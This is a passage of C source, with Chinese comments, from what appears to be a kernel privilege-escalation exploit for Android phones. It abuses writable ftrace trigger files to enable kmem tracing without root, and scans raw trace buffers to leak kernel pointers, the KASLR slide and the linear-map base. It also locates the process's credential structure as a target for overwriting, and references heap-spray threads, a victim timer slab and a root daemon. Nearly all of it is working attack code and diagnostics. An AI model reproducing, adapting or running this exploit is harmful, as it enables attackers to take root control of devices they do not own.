	(void) signal(SIGINT, SIG_IGN);
	(void) signal(SIGQUIT, SIG_IGN);
	(void) signal(SIGTERM, SIG_IGN);
	(void) signal(SIGPIPE, SIG_IGN);
	{
		int nul = open("/dev/null", O_RDWR);

		if (nul >= 0) {
			(void) dup2(nul, 0);
			(void) dup2(nul, 1);
			(void) dup2(nul, 2);
			if (nul > 2)
				close(nul);
		}
	}
	for (;;)
		pause();
}

/* ========================= rootd 前向声明 ========================= */
/*
 * 定义在文件后半（rootd 段），但 holder 与 fake_mode 要用，所以先声明。
 * 重复声明同一原型是合法的。
 */
static void rootd_run(void);
static int rootd_probe(void);
static int rootd_client(int argc, char **argv);
static int rootd_stop(void);

/* ============================ tracefs ============================ */

static void enable_events(void)
{
	static const char *evs[] = {
		"enable_event:kmem:kmem_cache_alloc\n",
		"enable_event:kmem:mm_page_free\n",
		"enable_event:kmem:mm_page_alloc\n",
	};
	/*
	 * 为什么走 rss_stat/trigger 而不是直接写 enable：
	 *   /sys/kernel/tracing/events/kmem/<event>/enable 是 0400 root，shell 写不了；
	 *   而 trigger 文件对 shell 可写，enable_event:<sys>:<ev> 能把事件打开。
	 * 直写那一版放在后面当备用，失败不报错（本来就会失败）。
	 */
	for (unsigned i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
		if (wr(TR "/events/kmem/rss_stat/trigger", evs[i]) == 0)
			logf("[trace] trigger ok: %s", evs[i] + 13);
	(void) wr(TR "/events/kmem/kmem_cache_alloc/enable", "1");
	(void) wr(TR "/events/kmem/mm_page_alloc/enable", "1");
	(void) wr(TR "/events/kmem/mm_page_free/enable", "1");
	/*
	 * 4096 是为了让 trace 窗口不丢事件，但它是【内核全局】的：进程死了不会
	 * 自己缩回去。所以先把原值落到文件里，clean 才知道还原成多少 ——
	 * clean 是另一个进程，拿不到这里的局部变量。
	 */
	record_orig_state();
	(void) wr(TR "/buffer_size_kb", "4096");
}

static void drain_cpu(int cpu)
{
	unsigned char tmp[65536];
	char path[128];
	int fd;

	snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
	fd = open(path, O_RDONLY | O_NONBLOCK);
	if (fd < 0)
		return;
	while (read(fd, tmp, sizeof(tmp)) > 0)
		;
	close(fd);
}

static void drain_all(void)
{
	for (int c = 0; c < 8; c++)
		drain_cpu(c);
}

/*
 * 数 /trace 文本里某个事件的行数（非消费式，读完只会丢掉自己的 FILE）。
 *
 * 为什么需要：raw 解析和“事件到底开没开”是两件独立的事。
 *   文本里有行、raw 里没记录  -> 事件开了，是我的字段偏移错了；
 *   文本里也没行              -> 事件根本没开，跟解析无关。
 * 没有这个区分，下次又是“只能猜”。
 */
static int txt_count(const char *needle)
{
	FILE *f = fopen(TR "/trace", "r");
	char line[512];
	int n = 0;

	if (!f)
		return -1;
	while (fgets(line, sizeof(line), f))
		if (strstr(line, needle))
			n++;
	fclose(f);
	return n;
}

static void trace_start(void)
{
	wr(TR "/tracing_on", "0");
	wr(TR "/trace", "\n");
	drain_all();
	reset_raw();
	wr(TR "/tracing_on", "1");
}

static void trace_stop(void)
{
	wr(TR "/tracing_on", "0");
}

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
	char path[128];
	size_t tot = 0;
	int fd;

	snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
	fd = open(path, O_RDONLY | O_NONBLOCK);
	if (fd < 0)
		return -1;
	while (tot < cap) {
		ssize_t r = read(fd, buf + tot, cap - tot);

		if (r <= 0)
			break;
		tot += (size_t) r;
	}
	close(fd);
	return (long) tot;
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
	size_t tot = 0;

	if (fd < 0)
		return 0;
	while (tot < cap) {
		ssize_t r = read(fd, buf + tot, cap - tot);

		if (r <= 0)
			break;
		tot += (size_t) r;
	}
	return (long) tot;
}

/*
 * 读【所有】CPU 的 raw 缓冲，拼到同一个数组里。
 *
 * 为何不能只读 g_cpu：
 *   kmem_cache_alloc 记录进的是【发生分配的那个 CPU】的 per-CPU 缓冲。
 *   就算子进程用 sched_setaffinity 钉在 cpu2，exec 里的 prepare_bprm_creds()
 *   仍然是在子进程实际被调度到的那一刻执行的，而 fork 返回到拿到 hello
 *   之间有一段迁移窗口。可靠的做法就是全读 —— 后面一律按 pid 过滤，
 *   多读几个 CPU 不会引入假阳性（pid 不匹配直接丢掉）。
 */
static long read_all_cpus(unsigned char *buf, size_t cap)
{
	size_t tot = 0;

	for (int c = 0; c < 8; c++) {
		long r;

		if (cap < tot + 0x20000)
			break;
		r = read_cpu(c, buf + tot, cap - tot - 0x1000);
		if (r > 0)
			tot += (size_t) r;
	}
	return (long) tot;
}

/*
 * Raw ftrace 字段布局（per-boot 事件 id，文本元数据在 shell 域读不到）：
 *   kmem_cache_alloc: [i-4] pid, [i] site, [i+8] ptr, [i+16] req, [i+24] alloc
 *   mm_page_alloc/free: [i-8] type, [i-4] pid, [i] pfn, [i+8] order
 */
static int scan_timer_allocs(const unsigned char *b, size_t n, int pid,
			     unsigned long long *out, int max,
			     unsigned long long *first_site)
{
	int cnt = 0;

	for (size_t i = 8; i + 32 <= n; i += 4) {
		unsigned long long site, ptr;

		if (u32(b, i - 4) != (unsigned) pid)
			continue;
		site = u64(b, i);
		if ((site & 0x1fffffULL) != TIMER_SITE_LOW21)
			continue;
		if (first_site && !*first_site)
			*first_site = site;   /* 只要 site 对就能定 slide */
		ptr = u64(b, i + 8);
		if (u64(b, i + 16) != TIMER_ALLOC ||
		    u64(b, i + 24) != TIMER_ALLOC || !is_kernel_ptr(ptr))
			continue;
		if (cnt < max)
			out[cnt++] = ptr;
	}
	return cnt;
}

static int scan_task_allocs(const unsigned char *b, size_t n, int pid,
			    unsigned long long *out)
{
	int found = 0;

	for (size_t i = 8; i + 32 <= n; i += 4) {
		unsigned long long ptr, req, alloc;

		if (u32(b, i - 4) != (unsigned) pid)
			continue;
		ptr = u64(b, i + 8);
		req = u64(b, i + 16);
		alloc = u64(b, i + 24);
		if (!is_kernel_ptr(ptr))
			continue;
		if (req != TASK_ALLOC && alloc != TASK_ALLOC)
			continue;
		*out = ptr;
		found++;
	}
	return found;
}

/*
 * kmem_cache_alloc 的 raw 字段布局（【与 scan_timer_allocs / scan_task_allocs 一致】）：
 *
 *   [i-4]  pid        （trace_entry.pid）
 *   [i]    call_site
 *   [i+8]  ptr
 *   [i+16] bytes_req   (= s->object_size)
 *   [i+24] bytes_alloc (= s->size)
 *
 * 【这里曾经写错过，是一个真实 bug】
 *   旧版用的是 [i]=ptr / [i+8]=req / [i+16]=alloc / [i-8]=site，
 *   比正确布局整体偏了 8 字节。后果是：同一份缓冲里，
 *   scan_task_allocs 能用（布局 B）找到 1 条，而这里永远 return 0。
 *   实测日志就是这么写的：
 *       [cred] attempt=0 ... R=0 task=0xffffff88d5026680 recs=0 task_recs=1
 *                                 ^ 空                          ^ 非0
 *   一个“找到”、一个“找不到”，同一份数据、同一个 pid 过滤器 ——
 *   唯一的区别就是字段偏移。
 *
 * 【为何不再写死 0xb0 / 0xc0】
 *   CRED_REQ = sizeof(struct cred)，CRED_ALLOC = cache->size。cred_jar 用
 *   SLAB_HWCACHE_ALIGN 创建，所以 176 会被对齐到 192：0xb0 / 0xc0。
 *   但跨版本跨 config 会变，所以同时接受 /proc/slabinfo 里 cred_jar 的
 *   object_size。
 */
static unsigned g_cred_sz;

static unsigned cred_jar_objsize(void)
{
	FILE *f;
	char line[256];
	unsigned v = 0;

	if (g_cred_sz)
		return g_cred_sz;
	f = fopen("/proc/slabinfo", "r");
	if (!f)
		return 0;
	while (fgets(line, sizeof line, f)) {
		char nm[64];
		unsigned act, tot, osz;

		if (sscanf(line, "%63s %u %u %u", nm, &act, &tot, &osz) == 4 &&
		    !strcmp(nm, "cred_jar")) {
			v = osz;
			break;
		}
	}
	fclose(f);
	g_cred_sz = v;
	return v;
}

static int g_cred_cand_logged;

/* 把 cred_jar 那一行原样打出来：不靠记忆背 slabinfo 的列含义 */
static void log_slabinfo_cred(void)
{
	FILE *f = fopen("/proc/slabinfo", "r");
	char line[256];

	if (!f) {
		logf("[slab] 读不到 /proc/slabinfo\n");
		return;
	}
	while (fgets(line, sizeof line, f)) {
		if (strncmp(line, "cred_jar", 8) == 0) {
			line[strcspn(line, "\n")] = 0;
			logf("[slab] %s\n", line);
			break;
		}
	}
	fclose(f);
}

struct cred_cand {
	unsigned long long ptr, site;
	unsigned req, alc;
};

/*
 * 把这个窗口里 pid 的 cred 尺寸候选收进来。
 *
 * 【为何要限带】之前是先收“所有小对象”再截前 16 条，于是真正那条
 * 0xb8/0xc0 经常被前面一堆 0x40/0x40 挤掉（实测：16 个候选里只有第 5 条
 * 是 0xb8/0xc0，剩下的全是 0x40/0x48/0x38/0xd0）。结果永远是“候选不唯一，
 * 拒写”。现在只收 cred 尺寸带，就不会被噪声挤掉。
 *
 * 带宽取 req ∈ [0xa0,0xd0]：覆盖 0xb0/0xb8 两种 CONFIG_KEYS 组合，
 * 也容忍开了 DEBUG_CREDENTIALS（+16）的 0xc0/0xc8。
 */
static int collect_pid_allocs(const unsigned char *b, size_t n, int pid,
			      struct cred_cand *out, int max)
{
	int found = 0;

	for (size_t i = 8; i + 32 <= n; i += 4) {
		unsigned long long ptr, site;
		unsigned req, alc;

		if (u32(b, i - 4) != (unsigned) pid)
			continue;
		ptr = u64(b, i + 8);
		site = u64(b, i);
		req = (unsigned) u64(b, i + 16);
		alc = (unsigned) u64(b, i + 24);
		if (!is_kernel_ptr(ptr) || !is_kernel_ptr(site))
			continue;
		if (!req || !alc || alc < req || req < 0xa0 || req > 0xd0 ||
		    alc > 0x140)
			continue;
		if (found < max) {
			out[found].ptr = ptr;
			out[found].site = site;
			out[found].req = req;
			out[found].alc = alc;
		}
		found++;
	}
	return found;
}

/*
 * 整个缓冲【不分 pid】的 (req,alloc) 直方图。
 *
 * 这是判定“尺寸猜没猜错”的唯一硬证据：如果满屏都没有 0xb0/0xc0，
 * 那就不是 pid/cpu 的问题，而是 cred 分配压根没被记录或尺寸不同。
 */
static void log_size_hist(const unsigned char *b, size_t n)
{
	struct {
		unsigned req, alc;
		int cnt;
	} h[12];
	int nh = 0, total = 0;

	for (size_t i = 8; i + 32 <= n; i += 4) {
		unsigned long long ptr = u64(b, i + 8);
		unsigned req, alc;
		int k;

		if (!is_kernel_ptr(ptr))
			continue;
		req = (unsigned) u64(b, i + 16);
		alc = (unsigned) u64(b, i + 24);
		if (!req || !alc || alc < req || req > 0x400 || alc > 0x800)
			continue;
		total++;
		for (k = 0; k < nh; k++)
			if (h[k].req == req && h[k].alc == alc)
				break;
		if (k == nh && nh < 12) {
			h[nh].req = req;
			h[nh].alc = alc;
			h[nh].cnt = 0;
			nh++;
		}
		if (k < nh)
			h[k].cnt++;
	}
	logf("[hist] 小对象分配记录共 %d 条，尺寸分布(top12)：", total);
	for (int k = 0; k < nh; k++)
		logf(" %#x/%#x x%d", h[k].req, h[k].alc, h[k].cnt);
	logf("\n");
}

/*
 * 学到的 prepare_creds() 调用点（call_site 的 low21 = 免 KASLR）。
 *
 * 为何这条线索最硬：kmem_cache_alloc 的 call_site 是【谁调的】。
 * exec 的 cred 只有一条路径 prepare_bprm_creds -> prepare_exec_creds ->
 * prepare_creds -> kmem_cache_alloc(cred_jar)，所以它的 low21 是固定的；
 * 而任何其它恰好也是 0xb8 的对象来自别的调用点。KASLR slide 是 2MB 整数倍，
 * low21 运行时不变 —— 和 TIMER_SITE_LOW21 用的是同一个原理。
 *
 * 第一次选中后记住它，后面几次 attempt 只用它去挑，相当于把
 * “尺寸匹配”升级成“尺寸 + 调用点都匹配”。
 */
static unsigned g_cred_site_low = CRED_SITE_LOW21;

/*
 * 从候选里挑 cred。返回 0=严格命中，1=退让命中，-1=没有候选，
 * -2=候选不唯一（拒绝写入，宁可不做也不打错地址）。
 *
 * 阶梯：
 *   0  req 与 alloc 都等于 CRED_REQ/CRED_ALLOC（或 slabinfo 的 cred_jar 尺寸）
 *   1  req ∈ {0xb8, 0xb0, 0xc0} 且 alloc ≥ req 且 alloc ≤ 0x140
 *   2  req ∈ [0xa0,0xd0] 且 alloc ≤ 0x140（纯区间，最退让）
 *
 * 每一阶都先去重（按 ptr），因为一次 exec 可能记下多条同一个地址的记录；
 * 去重后若还多于一 条，用 g_cred_site_low 投票；还是一多就拒写。
 */
static int pick_cred(const struct cred_cand *c, int n, unsigned osz,
		     unsigned long long *ptr_out, unsigned long long *site_out)
{
	(void) osz;	/* slabinfo 的 objsize 分不出 0xb0 / 0xb8，不参与判定 */

	for (int stage = 0; stage < 3; stage++) {
		int sel[16], ns = 0;

		for (int i = 0; i < n; i++) {
			int ok, dup = 0;

			if (stage == 0)
				/*
				 * 不能拿 slabinfo 的 objsize 当 req 的别名：
				 * cred_jar 那一行报的是 192 = 0xc0，而 0xb0 和 0xb8 都会被
				 * HWCACHE_ALIGN 对到 0xc0，两者在 slabinfo 里长得一模一样。
				 * 用 osz 去匹 req 等于把 req==0xc0 也当成 cred —— 而本机
				 * hist 里恰好真有一条 0xc0/0xc0（别的对象）。
				 */
				ok = (c[i].req == CRED_REQ ||
				      c[i].req == CRED_REQ_ALT) &&
				     c[i].alc == CRED_ALLOC;
			else if (stage == 1)
				ok = (c[i].req == CRED_REQ ||
				      c[i].req == CRED_REQ_ALT ||
				      c[i].req == CRED_ALLOC) &&
				     c[i].alc >= c[i].req && c[i].alc <= 0x140;
			else
				ok = c[i].req >= 0xa0 && c[i].req <= 0xd0 &&
				     c[i].alc <= 0x140;
			if (!ok)
				continue;
			for (int k = 0; k < ns; k++)
				if (c[sel[k]].ptr == c[i].ptr)
					dup = 1;
			if (!dup && ns < 16)
				sel[ns++] = i;
		}
		if (ns == 0)
			continue;
		if (ns > 1 && g_cred_site_low) {
			int keep[16], nk = 0;

			for (int k = 0; k < ns; k++)
				if ((unsigned)(c[sel[k]].site & 0x1fffffULL) ==
				    g_cred_site_low)
					keep[nk++] = sel[k];
			if (nk == 1) {
				ns = 1;
				sel[0] = keep[0];
			} else if (nk == 0) {
				/* 常量与本机不符时不能让它把正确的候选筛掉 */
				logf("[cred] [!] %d 个候选的 site_low 都不等于 %#x"
				     "，投票作废\n", ns,
				     g_cred_site_low);
			}
		}
		if (ns > 1) {
			logf("[cred] 歧义：%d 个候选（阶梯 %d）\n", ns, stage);
			for (int k = 0; k < ns; k++)
				logf("[cred]   歧义 ptr=%#llx site_low=%#llx req=%#x "
				     "alloc=%#x\n", c[sel[k]].ptr,
				     c[sel[k]].site & 0x1fffffULL, c[sel[k]].req,
				     c[sel[k]].alc);
			return -2;
		}
		*ptr_out = c[sel[0]].ptr;
		*site_out = c[sel[0]].site;
		if (stage == 0 && !g_cred_site_low)
			g_cred_site_low =
				(unsigned)(c[sel[0]].site & 0x1fffffULL);
		return stage == 0 ? 0 : 1;
	}
	return -1;
}

static int scan_cred_allocs(const unsigned char *b, size_t n, int pid,
			    unsigned long long *site_out,
			    unsigned long long *ptr_out)
{
	struct cred_cand cand[32];
	int nc, r;
	unsigned osz = cred_jar_objsize();

	nc = collect_pid_allocs(b, n, pid, cand, 32);
	if (g_cred_cand_logged < 16) {
		for (int i = 0; i < nc && g_cred_cand_logged < 16; i++) {
			logf("[cred] cand pid=%d ptr=%#llx site_low=%#llx req=%#x "
			     "alloc=%#x\n", pid, cand[i].ptr,
			     cand[i].site & 0x1fffffULL, cand[i].req,
			     cand[i].alc);
			g_cred_cand_logged++;
		}
	}
	if (nc == 0) {
		logf("[cred] 诊断: pid==%d 在这个窗口里没有 cred 尺寸"
		     "的分配\n", pid);
		log_size_hist(b, n);
		return 0;
	}
	r = pick_cred(cand, nc > 32 ? 32 : nc, osz, ptr_out, site_out);
	if (r == -2) {
		logf("[cred] 诊断: 候选不唯一，拒写（%d 个）\n",
		     nc > 32 ? 32 : nc);
		log_size_hist(b, n);
		return 0;
	}
	if (r < 0) {
		logf("[cred] 诊断: %d 个候选都不像 cred，拒写\n",
		     nc > 32 ? 32 : nc);
		log_size_hist(b, n);
		return 0;
	}
	logf("[cred] cnt=%d site_low=%#llx req=%#x alloc=%#x（%s）\n", nc,
	     *site_out & 0x1fffffULL, (unsigned) CRED_REQ,
	     (unsigned) CRED_ALLOC,
	     r == 0 ? "严格尺寸 + 唯一" : "退让阶梯 + 唯一");
	return 1;
}

static int scan_page_alloc_ours(const unsigned char *b, size_t n,
				unsigned long long slab_pfn)
{
	for (size_t i = 16; i + 12 <= n; i += 4) {
		unsigned long long pfn0 = u64(b, i);
		unsigned order = u32(b, i + 8);
		int pid;

		if (pfn0 >= (1ULL << 26) || order > 10)
			continue;
		/* id 标定成功时只要 alloc；没标定到就只能放宽，会有误报 */
		if (g_t_page_alloc && (u32(b, i - 8) & 0xffff) != g_t_page_alloc)
			continue;
		/*
		 * 【PD2304 是 order-3：4 个 8KB 对象 / 32KB slab】
		 * /proc/slabinfo: kmalloc-8k 8192 4 8
		 * 受害 posix_timers slab = order-1 = 8192 = 正好【一个】kmalloc-8k 对象。
		 *
		 * 所以不能要求 order==1（iQOO12 才是 order-1）。正确条件：
		 *   受害 pfn 落在这个块里 且 块是【本进程喷洒线程】拿到的。
		 * 剩下的“4 个对象里到底哪个是受害页”由 31-slot 全铺 + 长 settle 解决。
		 */
		if (slab_pfn < pfn0 || slab_pfn >= pfn0 + (1ULL << order))
			continue;
		pid = (int) u32(b, i - 4);
		for (int j = 0; j < SPRAY_THREADS; j++)
			if (pid == atomic_load(&g_spray_tids[j]))
				return 1;
	}
	return 0;
}

/*
 * 累计统计（跨整个 15 秒窗口，而不是只看最后一块）。
 *
 * 为何不能只看最后一块：读循环单个缓冲上限 32MB，最后一块可能只剩
 * 4096 字节；拿那一块做直方图会得出“我们没分配过”的错误结论。
 */
static long g_pa_seen, g_pa_ours, g_contain_any, g_contain_ours;
static long g_contain_exact, g_exact_ours;
static int g_ord[11];
static unsigned long long g_cur_slab_pfn;

static int pid_is_ours(int pid)
{
	for (int j = 0; j < SPRAY_THREADS; j++)
		if (pid == atomic_load(&g_spray_tids[j]))
			return 1;
	return 0;
}

static void acc_pa(const unsigned char *b, size_t n)
{
	for (size_t i = 16; i + 12 <= n; i += 4) {
		unsigned long long pfn0 = u64(b, i);
		unsigned order = u32(b, i + 8);
		int pid, mine;

		if (g_t_page_alloc && (u32(b, i - 8) & 0xffff) != g_t_page_alloc)
			continue;
		if (pfn0 >= (1ULL << 26) || order > 10)
			continue;
		g_pa_seen++;
		pid = (int) u32(b, i - 4);
		mine = pid_is_ours(pid);
		if (mine) {
			g_pa_ours++;
			g_ord[order]++;
		}
		if (g_cur_slab_pfn >= pfn0 &&
		    g_cur_slab_pfn < pfn0 + (1ULL << order)) {
			g_contain_any++;
			if (mine)
				g_contain_ours++;
		}
		if (order == 1 && pfn0 == g_cur_slab_pfn) {
			g_contain_exact++;
			if (mine)
				g_exact_ours++;
		}
	}
}

static void report_pa(void)
{
	logf("    mm_page_alloc: seen=%ld ours=%ld\n", g_pa_seen, g_pa_ours);
	logf("    contain_any=%ld contain_ours=%ld | exact=%ld exact_ours=%ld\n",
	     g_contain_any, g_contain_ours, g_contain_exact, g_exact_ours);
	for (int o = 0; o <= 10; o++)
		if (g_ord[o])
			logf("    ours order=%d x %d\n", o, g_ord[o]);
}

/*
 * ============ 事件 id 标定（不依赖任何 root 可读文件） ============
 *
 * 【为什么不能直读 id】
 *   /sys/kernel/tracing/events/kmem/mm_page_alloc/id 是 0400 root。
 *   shell 域 open() 直接 EACCES，读回来是 -1。
 *   我第一版把 g_t_page_alloc 托在它上面，于是：
 *       g_t_page_alloc = 0  ->  plant_base 的 type 过滤恒假  ->  np=0
 *       ->  投票 0 个  ->  best=0  ->  没有 base、也没有 slide
 *   一次就退化到底（leak / test / sel 全部死在 need_slide()）。
 *
 * 【参考项目的做法】
 *   不读 id，从 raw 里「看”出来：让同一个 pfn 先 alloc 一次、再 free 一次，
 *   两次的 type 不同，就得到 (alloc_type, free_type)。
 *
 * 【我这里用更硬的两个互斥窗口】
 *   窗口 A：mmap 32MB 并逐页写 -> 这个窗口里【只可能】出现 mm_page_alloc
 *   窗口 B：munmap 同一块         -> 这个窗口里【只可能】出现 mm_page_free
 *   两个窗口各自取 type 直方图 top-1，天然可分，不靠时序、不靠 pfn 配对。
 */
struct tcnt {
	unsigned t;
	int c;
};

static void page_type_hist(const unsigned char *b, size_t n, int pid,
			   struct tcnt *top, int ntop)
{
	static unsigned cnt[8192];

	memset(cnt, 0, sizeof(cnt));
	for (size_t i = 16; i + 12 <= n; i += 4) {
		unsigned t;

		if (u32(b, i - 4) != (unsigned) pid)
			continue;
		if (u64(b, i) >= (1ULL << 26))
			continue;
		if (u32(b, i + 8) > 10)
			continue;
		t = u32(b, i - 8) & 0xffff;
		if (t && t < 8192)
			cnt[t]++;
	}
	for (int k = 0; k < ntop; k++) {
		top[k].t = 0;
		top[k].c = 0;
	}
	for (unsigned t = 1; t < 8192 && ntop > 0; t++) {
		if (!cnt[t])
			continue;
		for (int k = 0; k < ntop; k++) {
			if ((int) cnt[t] > top[k].c) {
				for (int j = ntop - 1; j > k; j--)
					top[j] = top[j - 1];
				top[k].t = t;
				top[k].c = (int) cnt[t];
				break;
			}
		}
	}
}

static int calibrate_ids(unsigned char *raw)
{
	size_t len = 32u << 20;
	unsigned char *p;
	struct tcnt top[3];
	unsigned at = 0, ft = 0;
	int cat = 0, cft = 0, ta_alloc = -1, ta_free = -1;
	long n;
	int me = (int) getpid();

	if (g_t_page_alloc) {
		logf("[ids] 用命令行指定的 id: alloc=%u free=%u\n",
		     g_t_page_alloc, g_t_page_free);
		return 0;
	}

	/* ---------- 窗口 A：纯分配 ---------- */
	trace_start();
	p = mmap(NULL, len, PROT_READ | PROT_WRITE,
		 MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (p == MAP_FAILED) {
		trace_stop();
		logf("[-] ids: mmap 失败: %s\n", strerror(errno));
		return -1;
	}
	for (size_t i = 0; i < len; i += PAGE)
		p[i] = 1;
	trace_stop();
	/*
	 * 先读文本、再读 raw。反过来的话 raw 一读就把 ring buffer 消费了，
	 * /trace 里只剩其它 CPU 的残余（上次实测窗口 A 显示 0/0 就是这么来的）。
	 */
	ta_alloc = txt_count("mm_page_alloc:");
	ta_free = txt_count("mm_page_free:");
	n = read_cpu(g_cpu, raw, 32u << 20);
	page_type_hist(raw, n > 0 ? (size_t) n : 0, me, top, 3);
	at = top[0].t;
	cat = top[0].c;
	logf("[ids] 窗口A(纯分配) raw=%ld  top: %u/%d  %u/%d  %u/%d\n", n,
	     top[0].t, top[0].c, top[1].t, top[1].c, top[2].t, top[2].c);
	logf("[ids] 窗口A 文本行数: mm_page_alloc=%d mm_page_free=%d\n",
	     ta_alloc, ta_free);

	/* ---------- 窗口 B：纯释放 ---------- */
	trace_start();
	munmap(p, len);
	trace_stop();
	ta_alloc = txt_count("mm_page_alloc:");
	ta_free = txt_count("mm_page_free:");
	n = read_cpu(g_cpu, raw, 32u << 20);
	page_type_hist(raw, n > 0 ? (size_t) n : 0, me, top, 3);
	ft = top[0].t;
	cft = top[0].c;
	logf("[ids] 窗口B(纯释放) raw=%ld  top: %u/%d  %u/%d  %u/%d\n", n,
	     top[0].t, top[0].c, top[1].t, top[1].c, top[2].t, top[2].c);
	logf("[ids] 窗口B 文本行数: mm_page_alloc=%d mm_page_free=%d\n",
	     ta_alloc, ta_free);

	if (!at || !ft || at == ft) {
		logf("[-] ids: 标定失败 (alloc=%u/%d free=%u/%d)\n", at, cat, ft,
		     cft);
		logf("[-] 说明 mm_page_* 根本没抓到。先跑 probe 看 trace 到底给了什么。\n");
		return -1;
	}
	g_t_page_alloc = at;
	g_t_page_free = ft;
	logf("[ids] page_alloc=%u (x%d)  page_free=%u (x%d)  <- 标定得出\n",
	     at, cat, ft, cft);
	return 0;
}

/* ============================ 线性映射 base ============================ */

struct base_slot {
	unsigned long long key;
	int cnt;
};

static unsigned long long plant_base(const unsigned char *b, size_t n, int pid,
				     const unsigned long long *ptrs, int nrec,
				     int *out_slabs, int *out_pfns)
{
	enum { MAXS = 256, MAXP = 512, HSIZE = 1 << 16 };
	unsigned long long slabs[MAXS], pfns[MAXP];
	static struct base_slot tab[HSIZE];
	int ns = 0, np = 0;
	unsigned long long best_base = 0, best_cnt = 0;

	memset(tab, 0, sizeof(tab));
	for (int i = 0; i < nrec && ns < MAXS; i++) {
		unsigned long long s = ptrs[i] & ~0x1fffULL;
		int dup = 0;

		for (int j = 0; j < ns; j++)
			if (slabs[j] == s) {
				dup = 1;
				break;
			}
		if (!dup)
			slabs[ns++] = s;
	}
	for (size_t i = 16; i + 12 <= n && np < MAXP; i += 4) {
		unsigned long long pfn = u64(b, i);
		int dup = 0;

		if (pfn >= (1ULL << 26) || (int) u32(b, i + 8) != 1 ||
		    u32(b, i - 4) != (unsigned) pid)
			continue;
		/*
		 * 不按 type 过滤。base = PAGE_OFFSET - memstart_addr 是一个
		 * 全局常量，任何一条 (slab, pfn) 配对都指向同一个 base ——
		 * 那条记录是 alloc 还是 free 完全不影响。多一类记录只会
		 * 增加票数，不会投错票。
		 */
		for (int j = 0; j < np; j++)
			if (pfns[j] == pfn) {
				dup = 1;
				break;
			}
		if (!dup)
			pfns[np++] = pfn;
	}
	for (int i = 0; i < ns; i++) {
		for (int j = 0; j < np; j++) {
			unsigned long long base = slabs[i] - (pfns[j] << 12);
			unsigned h;

			/*
			 * 剪枝：线性映射 base = PAGE_OFFSET - memstart_addr，
			 * 必定是 8KB 对齐（受害 slab 是 order-1），且在
			 * 0xffffff00..0xffffffc0 这段内。这能滤掉大量噪声配对。
			 */
			if ((base & 0x1fffULL) ||
			    base < 0xffffff0000000000ULL ||
			    base > 0xffffffc000000000ULL)
				continue;
			h = (unsigned) ((base >> 12) * 2654435761u) &
			    (HSIZE - 1);

			for (int k = 0; k < 64; k++, h = (h + 1) & (HSIZE - 1)) {
				if (!tab[h].key) {
					tab[h].key = base;
					tab[h].cnt = 1;
					break;
				}
				if (tab[h].key == base) {
					tab[h].cnt++;
					break;
				}
			}
		}
	}
	for (int i = 0; i < HSIZE; i++)
		if (tab[i].key && (unsigned long long) tab[i].cnt > best_cnt) {
			best_cnt = (unsigned) tab[i].cnt;
			best_base = tab[i].key;
		}
	*out_slabs = ns;
	*out_pfns = np;
	return best_cnt >= 8 ? best_base : 0;
}

static void raw_diag(const unsigned char *b, size_t n, int pid)
{
	int shown = 0, hits = 0;

	/*
	 * 定位假设：data+0x04=pid，data+0x08=site，data+0x10=ptr，
	 *           data+0x18=bytes_req，data+0x20=bytes_alloc
	 * 所以 i 指在 site 上时，pid 在 i-4。
	 * 这里把 i-24..i+32 全打出来，布局不对时一眼就能看出真实偏移。
	 */
	for (size_t i = 24; i + 32 <= n; i += 4) {
		if (u32(b, i - 4) != (unsigned) pid)
			continue;
		hits++;
		if (shown >= 4)
			continue;
		shown++;
		logf("  rec@%#zx site_lo21=%#llx: %#llx | %#llx | %#llx | %#llx | "
		     "%#llx | %#llx\n", i, u64(b, i) & 0x1fffffULL, u64(b, i - 8),
		     u64(b, i), u64(b, i + 8), u64(b, i + 16), u64(b, i + 24),
		     u64(b, i + 32));
	}
	logf("  pid==%d 的记录共 %d 条\n", pid, hits);
}

static int count_site_hits(const unsigned char *b, size_t n, int pid)
{
	int hits = 0;

	for (size_t i = 8; i + 32 <= n; i += 4)
		if (u32(b, i - 4) == (unsigned) pid &&
		    (u64(b, i) & 0x1fffffULL) == TIMER_SITE_LOW21)
			hits++;
	return hits;
}

/*
 * 不看 site，只看 req==alloc==0x108 的分配条数。
 * 用途：区分两种失败——
 *   alloc108>0 但 timer_recs=0  -> site 过滤器错（本次就是）
 *   alloc108==0                -> 事件本身没抓到
 */
static int count_alloc108(const unsigned char *b, size_t n, int pid)
{
	int hits = 0;

	for (size_t i = 8; i + 32 <= n; i += 4)
		if (u32(b, i - 4) == (unsigned) pid &&
		    u64(b, i + 16) == TIMER_ALLOC &&
		    u64(b, i + 24) == TIMER_ALLOC &&
		    is_kernel_ptr(u64(b, i + 8)))
			hits++;
	return hits;
}

/*
 * MemTotal：用来给 pfn 做上限校验。
 * 为什么要这个：base 一旦错一丁点，pfn 就是垃圾，后面的 slab_pfn 门禁全是假的。
 * 而 pfn 有个天然的物理上限 —— 不可能有哪个页框号超过实际内存。
 */
static unsigned long long mem_total_kb(void)
{
	FILE *f = fopen("/proc/meminfo", "r");
	char line[160];
	unsigned long long kb = 0;

	if (!f)
		return 0;
	while (fgets(line, sizeof(line), f))
		if (!strncmp(line, "MemTotal:", 9)) {
			kb = strtoull(line + 9, NULL, 10);
			break;
		}
	fclose(f);
	return kb;
}

/*
 * pfn 上限。
 *
 * 【这个校验的能力边界，先说清】
 * 它只能抓 “差出去 GB 级” 的粗错，抓不了细微偏移外。
 *   以本次实测两个 base 候选为例：
 *     base=0xffffff8000000000 -> pfn 0x85193b(8.7M) / 0x99df68(10.1M)
 *     base=0xffffff8800000000 -> pfn 0x5193b (0.3M) / 0x19df68(1.7M)
 *   两个候选都在 32GB 以下，单靠这个上限区分不了。
 * 真正能区分的是【投票收敛】：正确 base 会让 17 个 slab 里有 17 个同时
 * 撞上同一个 pfn，错误 base 只会散成噪声。所以收敛度是主判据，
 * 这里只当“粗错”的护栏。
 */
static unsigned long long max_plausible_pfn(void)
{
	unsigned long long kb = mem_total_kb();
	unsigned long long lim = kb ? (kb / 4ULL) * 2ULL : 0;

	if (lim < 0x2000000ULL)      /* 至少给 32GB 的页框范围 */
		lim = 0x2000000ULL;
	return lim;
}

static int pfn_plausible(unsigned long long pfn)
{
	unsigned long long lim = max_plausible_pfn();

